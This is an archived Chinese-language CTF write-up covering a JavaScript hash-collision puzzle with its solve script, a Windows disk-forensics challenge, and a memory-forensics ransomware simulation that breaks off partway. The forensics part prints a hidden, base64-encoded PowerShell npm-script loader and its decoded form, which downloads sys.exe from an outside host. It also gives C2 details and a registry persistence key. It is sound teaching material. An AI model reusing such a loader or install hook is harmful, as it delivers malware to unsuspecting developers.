---
title: Securinets CTF Quals 2025
author: aristore
blog_name: Home | Aristore
blog_url: https://www.aristore.top/
source_url: https://www.aristore.top/posts/SecurinetsCTFQuals2025
published_at: '2026-12-29'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: Securinets CTF Quals 2025 writeup covers a JavaScript hash collision in md7 by exploiting digit reversal and modulo
  mapping, alongside forensic analysis of a Wi...
license: 版权归原作者所有
content_hash: sha256:23de1eca9395ed9184d2dacbb582eb8cfcd4c3af2b73e3f76a7843111a6e0247
---

> **原文标题**：Securinets CTF Quals 2025
> **作者 / 博客**：aristore（[Home | Aristore](https://www.aristore.top/)）
> **原文链接**：<https://www.aristore.top/posts/SecurinetsCTFQuals2025>
> **发布日期**：2026-12-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# Misc

## md7

### Challenge

> md5 and md6 didnt’t settle with me when i’m dealing with numbers , so I’m presenting to you my md7 hashing factory

js

```js
1const fs = require("fs");
2const readline = require("readline");
3const md5 = require("md5");
4
5const rl = readline.createInterface({
6  input: process.stdin,
7  output: process.stdout
8});
9
10function askQuestion(query) {
11  return new Promise(resolve => rl.question(query, resolve));
12}
13
14
15function normalize(numStr) {
16  if (!/^\d+$/.test(numStr)) {
17    return null;
18  }
19  return numStr.replace(/^0+/, "") || "0";
20}
21
22console.log("Welcome to our hashing factory ");
23console.log("let's see how much trouble you can cause");
24
25function generateHash(input) {
26  input = input
27    .split("")
28    .reverse()
29    .map(d => ((parseInt(d, 10) + 1) % 10).toString())
30    .join("");
31
32  const prime1 = 31;
33  const prime2 = 37;
34  let hash = 0;
35  let altHash = 0;
36
37  for (let i = 0; i < input.length; i++) {
38    hash = hash * prime1 + input.charCodeAt(i);
39    altHash = altHash * prime2 + input.charCodeAt(input.length - 1 - i);
40  }
41
42  const factor = Math.abs(hash - altHash) % 1000 + 1;
43  const normalized = +input;
44  const modulator = (hash % factor) + (altHash % factor);
45  const balancer = Math.floor(modulator / factor) * factor;
46  return normalized + balancer % 1;
47}
48
49(async () => {
50  try {
51    const used = new Set();
52
53    for (let i = 0; i < 100; i++) {
54      const input1 = await askQuestion(`(${i + 1}/100) Enter first number: `);
55      const input2 = await askQuestion(`(${i + 1}/100) Enter second number: `);
56
57      const numStr1 = normalize(input1.trim());
58      const numStr2 = normalize(input2.trim());
59
60      if (numStr1 === null || numStr2 === null) {
61        console.log("Only digits are allowed.");
62        process.exit(1);
63      }
64
65      if (numStr1 === numStr2) {
66        console.log("Nope");
67        process.exit(1);
68      }
69
70      if (used.has(numStr1) || used.has(numStr2)) {
71        console.log("😈");
72        process.exit(1);
73      }
74
75
76      used.add(numStr1);
77      used.add(numStr2);
78
79      const hash1 = generateHash(numStr1);
80      const hash2 = generateHash(numStr2);
81
82      if (md5(hash1.toString()) !== md5(hash2.toString())) {
83        console.log(`⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣤⣾⠟⠷⣦⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
84⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣀⣀⣤⣤⣾⠿⢫⡤⠀⣄⢈⠛⠷⣄⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
85⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣤⡶⠛⠋⢡⣾⡿⣿⡴⠁⠀⠀⣿⣾⣿⡁⠈⠛⠶⣤⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
86⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣴⣦⣤⡀⠀⠀⠀⠀⢀⣤⡾⠟⠋⠐⠂⠸⠿⣿⣿⠿⠀⠩⠛⠀⠛⠻⣦⡅⠀⠀⠀⠀⠙⢧⡄⠀⠀⠀⠀⠀⠀⠀⠀
87⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣿⣿⠌⠙⠷⣦⣴⡾⠟⡡⠴⠂⠀⠀⠀⠀⠀⠀⠙⠦⠴⣤⣄⡀⠛⠶⣽⣮⡀⠀⠀⠀⠀⠀⠻⡄⠀⠀⠀⠀⠀⠀⠀
88⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢹⣧⣰⢠⢞⡛⠉⠙⠋⠁⠀⠀⠀⠀⠀⠀⣀⡀⢄⡂⢰⡘⢿⢻⣤⢃⠄⡉⢻⡗⠀⠀⠀⠀⠀⢿⡀⠀⠀⠀⠀⠀⠀
89⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠸⣿⣿⡇⣸⡇⠀⠀⠀⠀⠀⠀⠀⢀⡀⢾⣋⡝⣬⣟⣴⣫⣟⢾⣶⣿⣾⣤⣭⣿⠀⠀⠀⠀⠀⠘⣷⠀⠀⠀⠀⠀⠀
90⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢿⣿⣧⣿⡇⠀⠀⠀⠀⠀⠀⢠⣼⠏⣾⣿⣽⣿⣿⣿⣷⣿⣿⣿⣿⣿⣿⣿⣿⣷⣄⠀⠀⡀⡀⣽⣇⠀⠀⠀⠀⠀
91⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠘⣿⣿⣼⡧⠀⠀⠈⢀⣱⣘⣿⣿⣋⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣹⣿⣿⣿⣿⣤⠃⡜⢻⣟⣿⡇⠀⠀⠀⠀
92⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢹⣯⣽⡗⣌⣺⠡⣘⣾⣿⣿⣿⣯⣞⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣶⣹⣿⣿⣿⢧⣙⣔⣻⣿⣿⣿⡀⠀⠀⠀
93⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢈⣿⣿⣿⡹⢛⠶⣾⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡧⢌⠹⢹⣾⣿⢿⡇⠀⠀⠀
94⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣿⣿⠿⣷⣌⢺⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠐⢪⡐⣣⣿⣿⣿⠇⠀⠀⠀
95⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠠⣿⡿⠀⠉⣿⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⢉⣦⣍⣝⣿⣿⠏⠀⠀⠀⠀
96⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠐⣿⠁⢰⠀⠁⢘⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡟⣩⠒⢢⢰⡘⣿⣿⡏⠀⠀⠀⠀⠀
97⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣿⣦⠟⠀⠀⠈⢩⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠱⠀⠈⠄⢂⣿⣿⣿⠁⠀⠀⠀⠀⠀
98⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠹⣿⡄⠀⠀⠀⠀⠀⠻⢿⣿⣿⣿⣿⡿⢟⣿⣿⣿⣿⢛⣿⣿⣿⡿⠉⠀⠀⠀⠀⢠⣸⣿⡏⠀⠀⠀⠀⠀⠀
99⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣴⡾⠟⠛⠛⠳⣶⣿⣟⢆⠀⠀⠀⠀⠀⠀⠙⣿⣿⣿⠱⣋⠔⡢⠑⣎⠣⣜⣶⠿⠃⠀⠀⠀⠀⠀⠠⠇⣿⠁⠀⠀⠀⠀⠀⠀
100⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣀⣀⣠⣤⠤⣤⣤⣼⠏⠀⠀⠀⠀⠀⠀⠙⠿⣿⣷⣄⠀⠀⠀⠀⠀⠈⠹⣿⡆⡑⠈⠄⠑⠨⢹⣥⣲⡶⠀⠀⠀⠀⠀⠀⠀⠀⣿⠀⠀⠀⠀⠀⠀⠀
101⠀⠀⠀⠀⠀⠀⢀⣠⡴⢾⣿⡿⠟⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠐⠀⣿⣿⠀⠀⠀⠀⠀⠀⠀⠈⢿⣾⣅⠀⢈⠡⢩⣿⣿⣆⠀⠀⠀⠀⠀⠀⠀⠀⣿⠀⠀⠀⠀⠀⠀⠀
102⠀⠀⢀⣀⣴⣾⡟⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⣥⠀⠀⠀⠀⠀⠀⠀⠀⢀⣴⣿⢣⠀⠀⠀⢀⠀⠀⠀⢢⣾⣿⣿⣶⡼⢣⣽⣿⣻⡿⠀⠀⠀⠀⠀⠀⠀⠀⠈⢷⣄⠀⠀⠀⠀⠀
103⣤⡾⠋⠉⠀⠀⠹⠇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⣿⣷⢦⣄⣀⣠⣤⣴⣶⣿⣿⠟⠉⠀⠀⠀⠀⢳⡀⠀⢸⠟⢿⣿⣿⣿⣿⣿⣿⠟⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠉⠳⣄⠀⠀⠀
104⣿⠁⠀⠀⠀⠀⠈⠻⠦⠄⠀⠀⠀⠀⠀⠀⠀⠀⢿⣿⣿⣮⣭⣥⣶⣾⣿⠟⠁⠀⠀⠀⠀⠀⠀⠈⢷⣦⡀⢛⡾⣿⣿⣿⣿⢿⣭⡖⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⢳⣄⠀
105⣿⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢹⣟⡛⡟⢿⢻⣟⣿⣿⠔⠂⠀⠀⠀⠀⠀⠀⠀⠀⠸⣷⣾⡐⣿⣿⣿⣼⡿⡟⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠹⣆
106⣟⠀⠀⠀⠀⣠⡄⠀⠀⠀⠀⢻⡄⠀⠀⠀⠀⠀⢸⡯⢜⠩⢖⡩⡟⠙⢿⣆⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠉⢿⣷⣿⣿⡿⠟⠟⡁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⡍
107⡇⠀⠀⠀⠀⣿⠇⠀⠀⠀⠀⢸⣇⠀⠀⠀⠀⠀⢸⣿⢎⡑⢮⣇⣇⠀⠀⢿⣷⣄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠩⠄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣀⡜
108⡇⠀⠀⠀⠀⢿⡇⠀⠀⠀⠀⢼⣯⠀⠀⠀⠀⠀⠘⣿⢦⣱⣾⣿⠋⠀⠀⠀⠹⣿⣷⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠠⡼
109⡿⠀⣀⠀⠀⢺⣇⠀⠀⠀⠀⣸⣿⡀⠀⠀⠀⣀⣼⠟⠛⠉⠉⠀⠀⠀⠀⠀⢀⣼⣿⣶⡀⠀⠤⢀⡤⣤⣙⡴⣀⢤⣄⠲⠤⢄⡀⣀⡀⢀⣀⣀⡀⠄⡀⡀⢀⡀⢀⠀⡄⢤⡈⣵⡐
110⣷⣀⠈⡄⢈⠽⣿⡀⠆⢀⡤⢸⣿⣷⣠⣠⣼⠟⠁⠀⢀⣤⡤⣤⣤⣤⢶⣩⣾⣿⣿⠼⣇⠀⡆⢦⡔⢦⢭⡹⣬⢏⠶⣭⣛⢮⡝⣧⣾⡱⢮⣱⣙⢦⡵⣩⡶⣜⣬⡳⣎⣧⣝⡶⣽
111⠟⠷⠿⠛⠾⠿⡿⢷⣯⣬⣵⣷⣾⣿⣯⣿⣷⣠⣤⣼⣩⣴⣦⣭⣴⣽⣿⣿⣟⣩⢃⡾⢀⢣⠼⣦⢽⣚⡶⣽⣎⣿⣻⢶⣯⣟⣾⣳⢯⣟⣯⣷⣻⢮⣽⣷⣻⡽⣾⡽⣽⢾⡽⣞⣷`);
112        process.exit(1);
113      }
114
115      console.log("Correct!");
116    }
117
118    console.log("\ngg , get your flag\n");
119    const flag = fs.readFileSync("flag.txt", "utf8");
120    console.log(flag);
121
122  } finally {
123    rl.close();
124  }
125})();
```

### Solution

本题要求与服务器进行100轮交互，每轮需要提供两个数字，服务器会使用一个给定的哈希函数对这两个数字进行校验，如果100轮校验全部通过就会返回flag

挑战的核心在于理解附件中提供的 `generateHash` 函数并找到一种方法来构造两个不同的输入使其产生相同的哈希值

javascript

```javascript
1function generateHash(input) {
2  // Step 1: reverse digits and map d → (d+1)%10
3  input = input
4    .split("")
5    .reverse()
6    .map(d => ((parseInt(d, 10) + 1) % 10).toString())
7    .join("");
8
9  const prime1 = 31;
10  const prime2 = 37;
11  let hash = 0;
12  let altHash = 0;
13
14  for (let i = 0; i < input.length; i++) {
15    hash = hash * prime1 + input.charCodeAt(i);
16    altHash = altHash * prime2 + input.charCodeAt(input.length - 1 - i);
17  }
18
19  const factor = Math.abs(hash - altHash) % 1000 + 1;
20  const normalized = +input;  // 转为数字
21  const modulator = (hash % factor) + (altHash % factor);
22  const balancer = Math.floor(modulator / factor) * factor;
23  return normalized + balancer % 1;
24}
```

我们可以将这个函数分解为三个主要步骤来理解：

**第一步：输入预处理**

javascript

```javascript
1input = input
2  .split("")
3  .reverse()
4  .map(d => ((parseInt(d, 10) + 1) % 10).toString())
5  .join("");
```

这部分代码对输入的数字字符串进行了转换：

1. `.split("")`：将字符串分割成单个字符的数组，例如 `"199"` 变为 `['1', '9', '9']`
2. `.reverse()`：翻转数组，例如 `['1', '9', '9']` 变为 `['9', '9', '1']`
3. `.map(d => ...)`：对数组中的每个数字字符 `d` 执行一个转换操作：
   - `parseInt(d, 10)`：将字符转换为数字
   - `+ 1`：加一
   - `% 10`：对10取模
   - 这个操作实际上是一个简单的替换密码：`0→1`, `1→2`, …, `8→9`, `9→0`
4. `.join("")`：将处理后的数组重新组合成一个字符串

**第二步：哈希计算**

javascript

```javascript
1const prime1 = 31;
2const prime2 = 37;
3let hash = 0;
4let altHash = 0;
5
6for (let i = 0; i < input.length; i++) {
7  hash = hash * prime1 + input.charCodeAt(i);
8  altHash = altHash * prime2 + input.charCodeAt(input.length - 1 - i);
9}
```

这部分代码计算了两个多项式滚动哈希（Polynomial Rolling Hash），`hash` 是对预处理后的字符串进行正向哈希计算，而 `altHash` 是对其进行反向哈希计算

**第三步：最终值计算与返回**

javascript

```javascript
1const factor = Math.abs(hash - altHash) % 1000 + 1;
2const normalized = +input;  // 转为数字
3const modulator = (hash % factor) + (altHash % factor);
4const balancer = Math.floor(modulator / factor) * factor;
5return normalized + balancer % 1;
```

1. `factor`, `modulator`, `balancer` 都是基于前面计算的 `hash` 和 `altHash` 生成的中间变量
2. `const normalized = +input;` 使用一元加号 `+` 将预处理后的字符串 `input` 转换成一个数字，这个转换会自动忽略字符串前导的零，例如字符串 `"0002"` 会被转换为数字 `2`
3. `return normalized + balancer % 1;` 是函数的返回值，由于 `balancer` 是一个整数（`Math.floor(...) * factor`），所以 `balancer % 1` 的结果**永远是 `0`**
4. 因此整个函数的返回值实际上就是 `normalized`，也就是预处理后的字符串去掉前导零并转换为数字的结果

**结论：** 函数的最终输出完全取决于第一步的预处理结果 **`generateHash(input) = Number(preprocess(input))`**

既然我们知道了函数的真实行为，我们的目标就变成了找到两个不同的输入 `num1` 和 `num2`，使得它们经过预处理后，转换成数字的结果相同

`preprocess(input)` 的关键在于两点：

1. 翻转字符串
2. 将每个数字 `d` 替换为 `(d+1)%10`（特别地，`'9'` 会变成 `'0'`）

利用 `'9'` -> `'0'` 这个特性，我们可以在一个数字的末尾添加任意数量的 `'9'`
让我们比较 `A` 和 `A + "999"` （其中 `A` 是任意数字字符串）的哈希过程。

- **对于输入 `A`:**

  1. 预处理得到 `transform(reverse(A))`。
  2. 转换为数字得到 `Number(transform(reverse(A)))`。
- **对于输入 `A + "999"`:**

  1. `reverse` 得到 `reverse("999") + reverse(A)`，即 `"999" + reverse(A)`
  2. `map` 转换：`transform("999")` 得到 `"000"`
  3. 预处理后的字符串为 `"000" + transform(reverse(A))`
  4. 转换为数字：`Number("000" + transform(reverse(A)))`，由于 `Number()` 会忽略前导零，这个结果与 `Number(transform(reverse(A)))` 完全相同

**结论：** 对于任意数字字符串 `A`，`generateHash(A)` 和 `generateHash(A + "999")` 的结果永远是相同的，这就构成了一个完美的哈希碰撞

python

```python
1from pwn import *
2
3# Connect to server
4r = remote("numbers.p2.securinets.tn", 7011)
5
6# Receive welcome
7print(r.recvuntil(b"cause").decode())
8
9for i in range(100):
10    # a = str(i+1), b = a + "999"
11    a = str(i + 1)
12    b = a + "999"
13
14    print(f"[{i+1}/100] Sending {a} and {b}")
15
16    r.recvuntil(f"({i+1}/100) Enter first number: ".encode())
17    r.sendline(a.encode())
18
19    r.recvuntil(f"({i+1}/100) Enter second number: ".encode())
20    r.sendline(b.encode())
21
22    # Read response
23    resp = r.recvline().decode().strip()
24    print(f"Response: {resp}")
25    if "Correct!" not in resp:
26        print("Failed!")
27        break
28
29# Get flag
30flag = r.recvall(timeout=2).decode()
31print("FLAG:", flag)
```

text

```
1...
2[100/100] Sending 100 and 100999
3Response: Correct!
4[x] Receiving all data
5[x] Receiving all data: 54B
6[+] Receiving all data: Done (54B)
7[*] Closed connection to numbers.p2.securinets.tn port 7011
8FLAG:
9gg , get your flag
10
11Securinets{floats_in_js_xddddd}
```

### FLAG

flag

```
🚩Securinets{floats_in_js_xddddd}
```

# Forensics

## Silent Visitor

### Challenge

> A user reported suspicious activity on their Windows workstation. Can you investigate the incident and uncover what really happened?
>
> <https://drive.google.com/file/d/1-usPB2Jk1J59SzW5T_2y46sG4fb9EeBk/view?usp=sharing>

### Solution

###### 1

> What is the SHA256 hash of the disk image provided?

用工具算一下就行

text

```
1文件名称: test.ad1
2文件大小: 0.98 GB (1,062,506,312 字节)
3MD5: e9870e7237052f8877e232409daa4634
4SHA1: 436e99d31fdeda041ab8141430402396c8f892f9
5SHA256: 122b2b4bf1433341ba6e8fefd707379a98e6e9ca376340379ea42edb31a5dba2
6SHA512: dc431dda49e8a2169dfc38de9e335c7609027ad0fdb0d8adf3a87a17b7aaa7cae4924f17c52fd64d422a12f42b91395da2160d2c677f76f883b82758ea84e711
7CRC32: e6059fa3
```

`122b2b4bf1433341ba6e8fefd707379a98e6e9ca376340379ea42edb31a5dba2`

###### 2

> Identify the OS build number of the victim’s system?

![SecurinetsCTFQuals2025-1](./images/01.webp)

`19045`

###### 3

> What is the ip of the victim’s machine?

![SecurinetsCTFQuals2025-2](./images/02.webp)

`192.168.206.131`

###### 4

> What is the name of the email application used by the victim?

找到目录 `F:\C___NONAME [NTFS]\[root]\Program Files\Mozilla Thunderbird`

`Thunderbird`

###### 5

> What is the email of the victim?

![SecurinetsCTFQuals2025-3](./images/03.webp)

`ammar55221133@gmail.com`

###### 6

> What is the email of the attacker?

![SecurinetsCTFQuals2025-4](./images/04.webp)

`masmoudim522@gmail.com`

###### 7

> What is the URL that the attacker used to deliver the malware to the victim?

`run this` 这封邮件内容如下：

text

```
1Hey hey! Just pushed up the starter code here: 👉 https://github.com/lmdr7977/student-api You can just clone it and run npm install, then npm run dev to get it going. Should open on port 3000. I set up a couple of helpful scripts in there too, so feel free to tweak whatever. Lmk if anything’s broken 😅
```

里面一个仓库地址 <https://github.com/lmdr7977/student-api>

在 [student-api/package.json at main · lmdr7977/student-api](https://github.com/lmdr7977/student-api/blob/main/package.json) 第 7 行找到恶意语句

powershell

```powershell
1powershell -NoLogo -NoProfile -WindowStyle Hidden -EncodedCommand \"JAB3ACAAPQAgACIASQBuAHYAbwBrAGUALQBXAGUAYgBSAGUAcQB1AGUAcwB0ACIAOwAKACQAdQAgAD0AIAAiAGgAdAB0AHAAcwA6AC8ALwB0AG0AcABmAGkAbABlAHMALgBvAHIAZwAvAGQAbAAvADIAMwA4ADYAMAA3ADcAMwAvAHMAeQBzAC4AZQB4AGUAIgA7AAoAJABvACAAPQAgACIAJABlAG4AdgA6AEEAUABQAEQAQQBUAEEAXABzAHkAcwAuAGUAeABlACIAOwAKAEkAbgB2AG8AawBlAC0AVwBlAGIAUgBlAHEAdQBlAHMAdAAgACQAdQAgAC0ATwB1AHQARgBpAGwAZQAgACQAbwA=\"
```

改成 `powershell -NoLogo -NoProfile -Command "[System.Text.Encoding]::Unicode.GetString([System.Convert]::FromBase64String('BASE64...'))"` 运行得到下面的内容

powershell

```powershell
1$w = "Invoke-WebRequest";
2$u = "https://tmpfiles.org/dl/23860773/sys.exe";
3$o = "$env:APPDATA\sys.exe";
4Invoke-WebRequest $u -OutFile $o
```

`https://tmpfiles.org/dl/23860773/sys.exe`

###### 8

> What is the SHA256 hash of the malware file?

在 `Users\ammar\AppData\Roaming` 找到 `sys.exe`

text

```
1文件名称: sys.exe
2文件大小: 6.15 MB (6,450,688 字节)
3MD5: 3a10179d48eb4f25f36f581391faff26
4SHA1: 343140c487120beb5704aaf2bae89cd84daa44a6
5SHA256: be4f01b3d537b17c5ba7dc1bb7cd4078251364398565a0ca1e96982cff820b6d
6SHA512: 0784f3118b173ac449db68fd31b407ad3579a339506d4cb6e24ce10655aecfea24e69bcd1588c32d6c5e9907a597e96cee27ba9fbac965f7b16c2555b3721619
7CRC32: 92b65ddf
```

`be4f01b3d537b17c5ba7dc1bb7cd4078251364398565a0ca1e96982cff820b6d`

###### 9

> What is the IP address of the C2 server that the malware communicates with?

直接丢沙箱分析 [奇安信情报沙箱](https://sandbox.ti.qianxin.com/sandbox/page/detail?type=file&id=AZm0H4FESZq0HOVfv1SA)

![SecurinetsCTFQuals2025-5](./images/05.webp)

`40.113.161.85`

###### 10

> What port does the malware use to communicate with its Command & Control (C2) server?

![SecurinetsCTFQuals2025-6](./images/06.webp)

`5000`

###### 11

> What is the url if the first Request made by the malware to the c2 server?

mcp 秒了（这题也许可以在虚拟机运行抓包进行流量分析，但是我刚把虚拟机打开就发现 mcp 跑出来了哈哈哈哈）

![SecurinetsCTFQuals2025-7](./images/07.webp)

`http://40.113.161.85:5000/helppppiscofebabe23`

###### 12

> The malware created a file to identify itself. What is the content of that file?

![SecurinetsCTFQuals2025-8](./images/08.webp)

在 `F:\C___NONAME [NTFS]\[root]\Users\Public\Documents\id.txt`

`3649ba90-266f-48e1-960c-b908e1f28aef`

###### 13

> Which registry key did the malware modify or add to maintain persistence?

![SecurinetsCTFQuals2025-9](./images/09.webp)

`HKEY_CURRENT_USER\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\MyApp`

###### 14

> What is the content of this registry?

同上题

`C:\Users\ammar\Documents\sys.exe`

###### 15

> The malware uses a secret token to communicate with the C2 server. What is the value of this key?

mcp 在之前逆向的过程中顺手秒了：

在 `main.main` 函数中，我们已经确认了C2服务器的基础URL是 `http://40.113.161.85:5000`。同时，在 `main.main` 函数的第188行，我注意到 `ptr_1 = ptr; // "e7bcc0ba5fb1dc9cc09460baaa2a6986"`，并且在第219行，这个 `ptr` 被赋值给了 `p_main_plant->Secret.ptr`。这意味着 `e7bcc0ba5fb1dc9cc09460baaa2a6986` 是恶意软件的一个秘密字符串。

`e7bcc0ba5fb1dc9cc09460baaa2a6986`

### FLAG

text

```
1What is the SHA256 hash of the disk image provided?
2Input: 122b2b4bf1433341ba6e8fefd707379a98e6e9ca376340379ea42edb31a5dba2
3Correct answer
4Identify the OS build number of the victim鈥檚 system?
5Input: 19045
6Correct answer
7What is the ip of the victim's machine?
8Input: 192.168.206.131
9Correct answer
10What is the name of the email application used by the victim?
11Input: Thunderbird
12Correct answer
13What is the email of the victim?
14Input: ammar55221133@gmail.com
15Correct answer
16What is the email of the attacker?
17Input: masmoudim522@gmail.com
18Correct answer
19What is the URL that the attacker used to deliver the malware to the victim?
20Input: https://tmpfiles.org/dl/23860773/sys.exe
21Correct answer
22What is the SHA256 hash of the malware file?
23Input: be4f01b3d537b17c5ba7dc1bb7cd4078251364398565a0ca1e96982cff820b6d
24Correct answer
25What is the IP address of the C2 server that the malware communicates with?
26Input: 40.113.161.85
27Correct answer
28What port does the malware use to communicate with its Command & Control (C2) server?
29Input: 5000
30Correct answer
31What is the url if the first Request made by the malware to the c2 server?
32Input: http://40.113.161.85:5000/helppppiscofebabe23
33Correct answer
34The malware created a file to identify itself. What is the content of that file?
35Input: 3649ba90-266f-48e1-960c-b908e1f28aef
36Correct answer
37Which registry key did the malware modify or add to maintain persistence?
38Input: HKEY_CURRENT_USER\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\MyApp
39Correct answer
40What is the content of this registry?
41Input: C:\Users\ammar\Documents\sys.exe
42Correct answer
43The malware uses a secret token to communicate with the C2 server. What is the value of this key?
44Input: e7bcc0ba5fb1dc9cc09460baaa2a6986
45Correct answer
46Sahaaaaaaaaaaa Securinets{de2eef165b401a2d89e7df0f5522ab4f}
47by enigma522
```

flag

```
🚩Securinets{de2eef165b401a2d89e7df0f5522ab4f}
```

## Lost File

### Challenge

> My friend told me to run this executable, but it turns out he just wanted to encrypt my precious file.
>
> And to make things worse, I don’t even remember what password I used. 😥
>
> Good thing I have this memory capture taken at a very convenient moment, right?
>
> netorgft15219885-my.sharepoint.com/:u:/g/personal/fsaidi_intrinsic_security/EfLtokTYbq5PjzwHlOGDsK8BVlrHZY8CASz2VIkJXPewpQ?e=mm6bhs
>
> mirror:
> [https://drive.google.com/file/d/1Vxd6M50—nzqK-9snaj1oujwK7va26Tx/view](https://drive.google.com/file/d/1Vxd6M50--nzqK-9snaj1oujwK7va26Tx/view)

### Solution

查看进程列表发现可疑进程 cmd.exe (PID 2284)，因为它的父进程 (PPID) 是 explorer.exe (PID 1512) ，即用户的桌面和文件管理器。当用户通过双击一个文件或者在“运行”中输入命令来启动一个程序时，这个新程序的父进程通常就是 explorer.exe，这很符合题目描述中的 “My friend told me to run this executable”，并且 cmd.exe 还是进程列表里最晚启动的一个进程

![SecurinetsCTFQuals2025-10](./images/10.webp)

因此下一步就要用 consoles 恢复在命令行窗口里输入和输出的内容

![SecurinetsCTFQuals2025-11](./images/11.webp)

发现用户在 `C:\Documents and Settings\RagdollFan2005\Desktop` 目录下给 `locker_sim.exe` 传了个参数 `hmmisitreallyts`

因此接下来要在磁盘镜像中找到这个程序：

![SecurinetsCTFQuals2025-12](./images/12.webp)

发现在这个目录下还存在一个看起来像是被加密过的文件 `to_encrypt.txt.enc`，把它也一起导出来

把 `locker_sim.exe` 丢给 mcp 分析得出以下结论：

> 程序使用 Windows CryptoAPI 实现 AES-256-CBC 加密；密钥与 IV 由一个拼接字符串的 SHA-256 摘要派生。具体流程如下：
>
> - 输入与环境收集
>   - 读取命令行参数 argv[1]（作为口令/标识）。
>   - 从注册表读取本机计算机名，失败则用 “UNKNOWN_HOST”。
>   - 读取同目录下 “secret_part.txt” 内容后立即删除该文件。
>   - 目标明文文件为 “to_encrypt.txt”。
> - 密钥派生
>   - 构造拼接字符串：payload = “<argv[1]>|<computer_name>|<secret_part>“（如果 secret_part 不存在则末尾 ’|’）。
>   - 对 payload 进行 SHA-256，得到 32 字节哈希 H。
>   - Key = H 的 32 字节。
>   - IV = H 的前 16 字节（通过把 H 的前 16 字节以栈连续内存传给 KP_IV）。
> - 加密实现（aes256_encrypt_simple）
>   - CryptAcquireContextA(…, PROV_RSA_AES, CRYPT_VERIFYCONTEXT) 获取提供者。
